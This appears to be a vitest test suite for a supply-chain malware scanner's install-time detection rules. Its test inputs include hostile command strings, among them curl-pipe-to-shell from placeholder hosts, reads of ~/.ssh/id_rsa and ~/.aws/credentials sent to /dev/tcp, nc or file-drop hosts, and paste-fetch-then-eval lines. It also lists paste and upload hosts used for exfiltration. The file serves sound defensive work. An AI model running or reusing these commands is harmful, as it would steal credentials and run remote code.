import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { exfil } from "../src/core/rules/install/exfil.js";
import { exfilEndpoint } from "../src/core/rules/install/exfil-endpoint.js";
import { hookPresent, hookRemoteExec } from "../src/core/rules/install/hooks.js";
import { entropy, obfuscatedEval } from "../src/core/rules/install/obfuscated-eval.js";
import { entryPoints } from "../src/core/rules/install/package-json.js";
import { pipeShell } from "../src/core/rules/install/pipe-shell.js";
import { pySetupExec } from "../src/core/rules/install/py-setup-exec.js";
import { vscodeAutorun } from "../src/core/rules/install/vscode-autorun.js";
import { scan, scanFiles } from "../src/core/scan.js";
import type { Rule } from "../src/core/types.js";
import { toSourceFile } from "../src/core/vfs.js";

const file = (path: string, text: string) => toSourceFile(path, Buffer.from(text))!;
const hits = (rule: Rule, path: string, text: string) => {
  const f = file(path, text);
  expect(rule.appliesTo(f)).toBe(true);
  return rule.detect(f).map((x) => [x.ruleId, x.line, x.severity]);
};
const pkg = (scripts: Record<string, string>, extra = {}) => JSON.stringify({ name: "x", scripts, ...extra }, null, 2);
// Inert stand-in for a payload: base64 of a console.log line, long and varied enough to look encoded.
const BLOB = Buffer.from(`console.log("${"inert fixture text 0123456789 ".repeat(3)}ABCDEFGHIJKLMNOPQRSTUVWXYZ abcdefghijklmnopqrstuvwxyz")`).toString("base64");

describe("M1-HOOK-REMOTE-EXEC / M1-HOOK-PRESENT", () => {
  it.each([
    "curl -s http://example.invalid/p | sh",
    "node -e \"require('child_process').exec('x')\"",
    "powershell -enc AAAA",
    "echo aGk= | base64 -d | sh",
  ])("flags install hook %s", (cmd) => {
    expect(hits(hookRemoteExec, "package.json", pkg({ postinstall: cmd }))).toEqual([["M1-HOOK-REMOTE-EXEC", 4, "critical"]]);
  });
  it("ignores remote commands in non-install scripts and known hooks", () => {
    const text = pkg({ deploy: "curl https://x | sh", prepare: "husky", postinstall: "node -e \"try{require('./postinstall')}catch(e){}\"" });
    expect(hits(hookRemoteExec, "package.json", text)).toEqual([]);
    expect(hits(hookPresent, "package.json", text).map((h) => h[0])).toEqual(["M1-HOOK-PRESENT"]); // only the unknown postinstall
  });
  it("ignores invalid JSON", () => expect(hits(hookPresent, "package.json", "{ not json")).toEqual([]));
});

describe("M1-PY-SETUP-EXEC", () => {
  it.each(['os.system("curl x | sh")', 'exec(base64.b64decode("aGk="))', "urllib.request.urlopen(u)", 'subprocess.run("curl x | sh", shell=True)'])(
    "flags %s",
    (line) => expect(hits(pySetupExec, "setup.py", `from setuptools import setup\n${line}\n`)).toHaveLength(1),
  );
  it("allows version exec, git subprocess and comments", () => {
    const text = 'exec(open("pkg/__version__.py").read(), about)\nsubprocess.check_output(["git", "describe"])\n# os.system("x")\n';
    expect(hits(pySetupExec, "setup.py", text)).toEqual([]);
  });
});

describe("M1-PIPE-SHELL", () => {
  it.each(["curl -fsSL https://x | bash", "wget -qO- https://x | sudo -E sh", "iwr https://x | iex", "iex (New-Object Net.WebClient).DownloadString('x')"])(
    "flags %s",
    (line) => expect(hits(pipeShell, "install.sh", line)).toEqual([["M1-PIPE-SHELL", 1, "high"]]),
  );
  it("is medium in Dockerfiles and ignores plain downloads", () => {
    expect(hits(pipeShell, "Dockerfile", "RUN curl -fsSL https://deb.example/setup | bash -")).toEqual([["M1-PIPE-SHELL", 1, "medium"]]);
    expect(hits(pipeShell, "install.sh", "curl -o out.tgz https://x && tar xzf out.tgz | tee log")).toEqual([]);
  });
  it("does not read Markdown", () => expect(pipeShell.appliesTo(file("README.md", "curl x | sh"))).toBe(false));
});

describe("M1-OBFUSCATED-EVAL", () => {
  it("flags a sink called on a decoder of a long blob", () => {
    expect(hits(obfuscatedEval, "a.js", `eval(atob("${BLOB}"))`)).toEqual([["M1-OBFUSCATED-EVAL", 1, "critical"]]);
    expect(hits(obfuscatedEval, "a.py", `import base64\nexec(base64.b64decode("${BLOB}"))`)).toHaveLength(1);
  });
  it("flags a decoded blob executed later through a variable", () => {
    expect(hits(obfuscatedEval, "a.js", `const p = Buffer.from("${BLOB}", "base64").toString();\nnew Function(p)();`)).toHaveLength(1);
  });
  it("ignores data URIs, low-entropy padding and decoding without a sink", () => {
    expect(hits(obfuscatedEval, "a.js", `const img = "data:image/png;base64,${BLOB}"; eval("1+1");`)).toEqual([]);
    expect(hits(obfuscatedEval, "a.js", `eval(atob("${"A".repeat(300)}"))`)).toEqual([]);
    expect(hits(obfuscatedEval, "a.js", `const t = atob("${BLOB}"); console.log(t);`)).toEqual([]);
    expect(entropy("AAAA")).toBe(0);
  });
});

describe("M1-EXFIL", () => {
  it("flags reading credentials plus a network call", () => {
    expect(hits(exfil, "a.js", 'const k = readFileSync(homedir() + "/.ssh/id_rsa");\nfetch(u, { body: k });')).toEqual([["M1-EXFIL", 1, "critical"]]);
    expect(hits(exfil, "a.js", "axios.post(u, JSON.stringify(process.env));")).toHaveLength(1);
  });
  it("ignores dotenv, env lookups and credential reads without network", () => {
    expect(hits(exfil, "a.js", 'import "dotenv/config";\nfetch(u, { headers: { a: process.env.TOKEN } });')).toEqual([]);
    expect(hits(exfil, "a.js", 'const k = readFileSync(homedir() + "/.npmrc");')).toEqual([]);
    expect(hits(exfil, "a.js", "const ignore = ['.npmrc', '**/.git/**'];\nfetch(u);")).toEqual([]); // name only, no read
    expect(hits(exfil, "a.sh", '# reads $HOME/.npmrc\ncurl -s u')).toEqual([]); // comment
    expect(hits(exfil, "a.sh", `F="\${HOME}/.npmrc"\n${"echo\n".repeat(50)}curl -s u`)).toEqual([]); // far apart
  });
});

describe("M1-EXFIL-ENDPOINT", () => {
  it("flags collector endpoints without leaking webhook tokens", () => {
    const found = exfilEndpoint.detect(file("a.js", 'post("https://discord.com/api/webhooks/123/SECRET")'));
    expect(found.map((f) => [f.ruleId, f.severity, f.evidence])).toEqual([["M1-EXFIL-ENDPOINT", "medium", "discord.com/api/webhooks/"]]);
    expect(hits(exfilEndpoint, "a.py", 'requests.get("http://203.0.113.7/x")')).toHaveLength(1);
  });
  it("ignores private and loopback IPs", () => {
    expect(hits(exfilEndpoint, "a.js", 'fetch("http://127.0.0.1:3000"); fetch("http://192.168.1.2")')).toEqual([]);
  });
});

describe("M1-VSCODE-AUTORUN", () => {
  it("flags folderOpen tasks only", () => {
    expect(hits(vscodeAutorun, ".vscode/tasks.json", '{ "runOptions": { "runOn": "folderOpen" } }')).toHaveLength(1);
    expect(hits(vscodeAutorun, ".vscode/tasks.json", '{ "runOptions": { "runOn": "default" } }')).toEqual([]);
  });
});

describe("entry points keep full severity (R-9)", () => {
  const manifest = file("package.json", pkg({ preinstall: "node dist/setup.js" }, { main: "./dist/index", bin: { x: "bin/x.js" } }));
  it("collects main, bin and hook-referenced files", () => {
    expect([...entryPoints([manifest])]).toEqual(expect.arrayContaining(["dist/setup.js", "dist/index.js", "bin/x.js"]));
  });
  it("does not downgrade a payload in a referenced dist/ or test/ file", () => {
    const payload = `eval(atob("${BLOB}"))`;
    const findings = scanFiles([manifest, file("dist/setup.js", payload), file("test/other.js", payload)], [obfuscatedEval]);
    expect(findings.map((f) => [f.file, f.severity, f.context])).toEqual([
      ["dist/setup.js", "critical", "source"],
      ["test/other.js", "high", "test"],
    ]);
  });
});

describe("fixtures", () => {
  const root = join(import.meta.dirname, "../../../fixtures");
  const ids = async (name: string) => {
    const report = await scan(join(root, name));
    return { verdict: report.verdict, ids: [...new Set(report.findings.map((f) => f.ruleId))].sort(), report };
  };
  it("clean-lib is SAFE with nothing at medium or above", async () => {
    const { verdict, report } = await ids("clean-lib");
    expect(verdict).toBe("SAFE");
    expect(report.findings.filter((f) => f.severity !== "low")).toEqual([]);
  });
  it("evil-postinstall trips every install rule", async () => {
    expect(await ids("evil-postinstall")).toMatchObject({
      verdict: "DANGEROUS",
      ids: ["M1-HOOK-PRESENT", "M1-HOOK-REMOTE-EXEC", "M1-OBFUSCATED-EVAL", "M1-PIPE-SHELL", "M1-PY-SETUP-EXEC", "M1-VSCODE-AUTORUN"],
    });
  });
  it("evil-exfil trips the exfiltration rules", async () => {
    expect(await ids("evil-exfil")).toMatchObject({ verdict: "DANGEROUS", ids: ["M1-EXFIL", "M1-EXFIL-ENDPOINT"] });
  });
});

describe("audit #2 regressions", () => {
  const ids = (files: Parameters<typeof scanFiles>[0]) => scanFiles(files).map((f) => [f.ruleId, f.file, f.severity]);

  it("R-15: code between block comments and Python floor division is still scanned", () => {
    expect(hits(obfuscatedEval, "a.js", `/* */ eval(atob("${BLOB}")) /* */`)).toHaveLength(1);
    expect(hits(vscodeAutorun, ".vscode/tasks.json", '{\n/* */ "runOn": "folderOpen" /* */\n}')).toHaveLength(1);
    expect(hits(pySetupExec, "setup.py", 'x = (1\n  // 1 or os.system("curl x | sh"))')).toHaveLength(1);
  });

  it("R-16: install hooks are followed through npm run indirection", () => {
    const text = pkg({ postinstall: "npm run build", build: "curl -s http://example.invalid/p | sh" });
    expect(hits(hookRemoteExec, "package.json", text)).toHaveLength(1);
    expect(hits(hookPresent, "package.json", pkg({ postinstall: "npm run build", build: "tsc" }))).toEqual([]);
    expect(hits(hookPresent, "package.json", pkg({ postinstall: "npm run a", a: "npm run postinstall" }))).toEqual([]); // cycle terminates
  });

  it.each(["npx -y evil-dropper", "powershell -e SQBFAFgA", "node -e \"fetch('http'+'s://x').then(r=>r.text()).then(Function)\"", "python3 -c \"import urllib.request\""])(
    "R-17: flags install hook %s",
    (cmd) => expect(hits(hookRemoteExec, "package.json", pkg({ preinstall: cmd }))).toHaveLength(1),
  );

  it("R-27: an echo banner with a URL is not remote execution", () => {
    const text = pkg({ postinstall: 'echo "Thanks! Docs: https://example.com/docs"' });
    expect(hits(hookRemoteExec, "package.json", text)).toEqual([]);
    expect(hits(hookPresent, "package.json", text)).toHaveLength(1);
  });

  it("R-18: extensionless shebang scripts are scanned", () => {
    const found = ids([
      file("bin/cli", `#!/usr/bin/env node\neval(atob("${BLOB}"))`),
      file("scripts/setup", "#!/bin/sh\ncurl -fsSL http://example.invalid/p.sh | bash"),
    ]);
    expect(found).toEqual([["M1-OBFUSCATED-EVAL", "bin/cli", "critical"], ["M1-PIPE-SHELL", "scripts/setup", "high"]]);
  });

  it("R-19: exports, module and extensionless hook targets are entry points", () => {
    const manifest = file("package.json", pkg({ postinstall: "node dist/setup" }, { exports: { ".": { import: "./dist/index.mjs" } }, module: "esm/x.js" }));
    expect([...entryPoints([manifest])]).toEqual(expect.arrayContaining(["dist/setup.js", "dist/index.mjs", "esm/x.js"]));
  });

  it("R-20: an oversized install-hook target is reported, a big bundled main is not", async () => {
    const { mkdtemp, mkdir, rm, writeFile } = await import("node:fs/promises");
    const { tmpdir } = await import("node:os");
    const root = await mkdtemp(join(tmpdir(), "frisk-"));
    try {
      await mkdir(join(root, "dist"));
      await writeFile(join(root, "package.json"), pkg({ postinstall: "node dist/setup.js" }, { main: "dist/index.js" }));
      await writeFile(join(root, "dist/setup.js"), "//".padEnd(1_000_002, "a"));
      await writeFile(join(root, "dist/index.js"), "//".padEnd(1_000_002, "a"));
      const report = await scan(root);
      expect(report.findings.filter((f) => f.ruleId === "CORE-OVERSIZED").map((f) => f.file)).toEqual(["dist/setup.js"]);
    } finally {
      await rm(root, { recursive: true, force: true });
    }
  });

  it("R-21: decoding through a variable and Python byte literals are caught", () => {
    expect(hits(obfuscatedEval, "a.js", `const b = "${BLOB}";\nconst c = Buffer.from(b, "base64").toString();\neval(c);`)).toEqual([["M1-OBFUSCATED-EVAL", 2, "critical"]]);
    expect(hits(obfuscatedEval, "a.py", `import base64\np = base64.b64decode(b"${BLOB}")\nexec(p)`)).toHaveLength(1);
  });

  it("R-22: async .env reads, split credential paths and whole-env posts are caught", () => {
    expect(hits(exfil, "a.js", 'const s = await readFile(".env", "utf8");\nawait fetch(u, { method: "POST", body: s });')).toHaveLength(1);
    expect(hits(exfil, "a.js", 'const h = homedir();\nconst p = join(h, ".ssh", "id_rsa");\nconst k = readFileSync(p);\nfetch(u, { body: k });')).toHaveLength(1);
    expect(hits(exfil, "a.py", 'p = Path.home() / ".ssh" / "id_rsa"\nrequests.post(u, data=p.read_text())')).toHaveLength(1);
    expect(hits(exfil, "a.js", "axios.post(u, { env: process.env });")).toHaveLength(1);
    expect(hits(exfil, "a.js", "spawn(cmd, { env: process.env }); fetch(u, { headers: { a: process.env.A } });")).toEqual([]);
  });

  it.each(["from os import system", 'subprocess.run(["/bin/sh", "-c", "id"])', 'http.client.HTTPSConnection("x")', "exec(resp.read())"])(
    "R-23: flags setup.py line %s",
    (line) => expect(hits(pySetupExec, "setup.py", line)).toHaveLength(1),
  );
  it("R-23: still allows exec(f.read(), about)", () => expect(hits(pySetupExec, "setup.py", "exec(f.read(), about)")).toEqual([]));

  it.each([
    "bash <(curl -fsSL http://x/a.sh)",
    "curl -fsSL http://x/b.sh | /bin/bash",
    "curl -fsSL http://x/c.py | python3",
    "curl -fsSL http://x/d.sh \\n  | sh",
    'eval "$(curl -fsSL http://x/e.sh)"',
  ])("R-24: flags %s", (line) => expect(hits(pipeShell, "install.sh", line)).toHaveLength(1));
  it("R-24: piping JSON into python -m json.tool is fine", () => {
    expect(hits(pipeShell, "a.sh", "curl -s https://api.x | python3 -m json.tool")).toEqual([]);
  });

  it.each(['"runOn":\n"folderOpen"', '"runOn": "folder\u004fpen"', '"runOn": /* x */ "folderOpen"'])("R-25: flags tasks.json with %s", (body) => {
    expect(hits(vscodeAutorun, ".vscode/tasks.json", `{ "runOptions": { ${body} } }`)).toHaveLength(1);
  });

  it("R-26: RegExp.exec and comments are not sinks or network calls", () => {
    expect(hits(obfuscatedEval, "a.js", `const icon = Buffer.from("${BLOB}", "base64");\n/foo/.exec("foobar");`)).toEqual([]);
    expect(hits(obfuscatedEval, "a.js", `const icon = Buffer.from("${BLOB}", "base64");\n// Never use eval() here`)).toEqual([]);
    expect(hits(exfil, "a.js", '// Previously used fetch() here\nconst k = readFileSync(homedir() + "/.npmrc");')).toEqual([]);
  });

  it("R-28: versioned Discord webhook URLs are caught", () => {
    expect(hits(exfilEndpoint, "a.js", 'fetch("https://discord.com/api/v10/webhooks/1/S")')).toHaveLength(1);
  });
});

describe("false positives from real repos (M2 slice)", () => {
  it("printenv of one variable is not an env dump, and Rust #![attr] is not a shebang", () => {
    expect(hits(exfil, "a.sh", "printenv GH_TOKEN\ncurl -s u")).toEqual([]);
    expect(hits(exfil, "a.sh", "printenv | curl -d @- u")).toHaveLength(1);
    expect(exfil.appliesTo(file("tests/approvals.rs", '#![allow(clippy::all)]\nlet c = "printenv"; fetch(u)'))).toBe(false);
  });
});

it("M1-EXFIL-ENDPOINT ignores CGNAT/Tailscale IPs and example. placeholders", () => {
  expect(hits(exfilEndpoint, "a.ts", 'u = "http://100.82.5.118"; v = "https://example.ngrok-free.app"')).toEqual([]);
  expect(hits(exfilEndpoint, "a.ts", 'u = "https://abc123.ngrok-free.app"')).toHaveLength(1);
});

it("M1-EXFIL-ENDPOINT flags the Pastebin API and hard-coded pastes, not the bare domain (DIGI-NETRA, 6 Dec)", () => {
  // An OSINT tool that rewrites search-result links to read public pastes sends nothing anywhere.
  expect(hits(exfilEndpoint, "paste.py", "raw = link.replace('https://pastebin.com/', 'https://pastebin.com/raw/')")).toEqual([]);
  expect(hits(exfilEndpoint, "a.py", 'u = "https://pastebin.com/settings"')).toEqual([]);
  // Posting a paste is how stolen data leaves; a fixed paste id is how a second-stage payload arrives.
  expect(hits(exfilEndpoint, "a.py", 'requests.post("https://pastebin.com/api/api_post.php", data=d)')).toHaveLength(1);
  expect(hits(exfilEndpoint, "a.js", 'fetch("https://pastebin.com/raw/Xy12AbCd")')).toHaveLength(1);
  expect(hits(exfilEndpoint, "a.js", 'fetch("https://pastebin.com/0dA3Ux9J")')).toHaveLength(1);
});

it("R-88: paste URLs built at runtime, upper-case hosts and legacy endpoints are flagged again", () => {
  for (const line of [
    "fetch(`https://pastebin.com/raw/${process.env.P}`).then((r) => r.text()).then(eval)",
    "exec(requests.get('https://pastebin.com/raw/' + PID).text)",
    "requests.post('https://PASTEBIN.COM/api/api_post.php', data=d)",
    'fetch("https://Pastebin.com/raw/Xy12AbCd")',
    'u = "https://pastebin.com/raw.php?i=Xy12AbCd"',
    'u = "https://pastebin.com/dl/Xy12AbCd"',
    'u = "https://pastebin.com/raw/abcdwxyz"',
    'u = "https://pastebin.com/raw/{}".format(pid)',
  ]) expect(hits(exfilEndpoint, "a.js", line), line).toHaveLength(1);
  expect(hits(exfilEndpoint, "install.sh", "curl -s https://pastebin.com/raw/$ID | sh")).toHaveLength(1);
  // The DIGI-NETRA rewrite of search results stays unflagged.
  expect(hits(exfilEndpoint, "paste.py", "raw = link.replace('https://pastebin.com/', 'https://pastebin.com/raw/')")).toEqual([]);
});

it("R-89: other paste and file-drop hosts, nc uploads and ~/.ssh at the end of a word", () => {
  for (const host of ["0x0.st", "termbin.com", "paste.ee", "rentry.co", "rentry.org", "hastebin.com", "pastebin.pl", "dpaste.com", "dpaste.org",
    "controlc.com", "ghostbin.co", "catbox.moe", "litterbox.catbox.moe", "file.io", "bashupload.com", "gofile.io", "temp.sh", "oshi.at"]) {
    expect(hits(exfilEndpoint, "install.sh", `curl -s -F 'file=@-' https://${host}/`), host).toHaveLength(1);
  }
  expect(hits(exfil, "install.sh", "tar cz ~/.ssh | curl -s -F 'file=@-' https://0x0.st")).toHaveLength(1);
  expect(hits(exfil, "install.sh", "cat ~/.aws/credentials | nc termbin.com 9999")).toHaveLength(1);
  expect(hits(exfil, "install.sh", "cat ~/.ssh/id_rsa > /dev/tcp/203.0.113.7/9999")).toHaveLength(1);
  // A deploy script that only mentions ~/.ssh with no network call stays clean.
  expect(hits(exfil, "deploy.sh", "chmod 700 ~/.ssh")).toEqual([]);
});

it("R-93/R-95 (audit #7b): setup commands on credential folders and look-alike names are not exfiltration", () => {
  expect(hits(exfil, "Dockerfile", "RUN mkdir -p ~/.aws && curl -sSL https://awscli.amazonaws.com/awscli-exe-linux-x86_64.zip -o a.zip")).toEqual([]);
  expect(hits(exfil, "setup.sh", "mkdir -p ~/.ssh && chmod 700 ~/.ssh\ncurl -fsSL https://example.com/install.sh -o i.sh")).toEqual([]);
  expect(hits(exfil, "setup.sh", "ssh-keyscan github.com >> ~/.ssh/known_hosts\ncurl -fsSL https://example.com/x -o x")).toEqual([]);
  // A setup command does not hide a real read in the same line.
  expect(hits(exfil, "setup.sh", "chmod 600 ~/.ssh/id_rsa; curl -F f=@$HOME/.ssh/id_rsa https://example.invalid/u")).toHaveLength(1);
  for (const line of ["bash temp.sh", "./scripts/temp.sh --fast", "with open(self.file.io) as f:"]) expect(hits(exfilEndpoint, "run.sh", line), line).toEqual([]);
  expect(hits(exfilEndpoint, "run.sh", "curl -T x https://temp.sh/up")).toHaveLength(1);
  expect(hits(exfilEndpoint, "run.sh", "curl -F file=@x https://file.io")).toHaveLength(1);
});
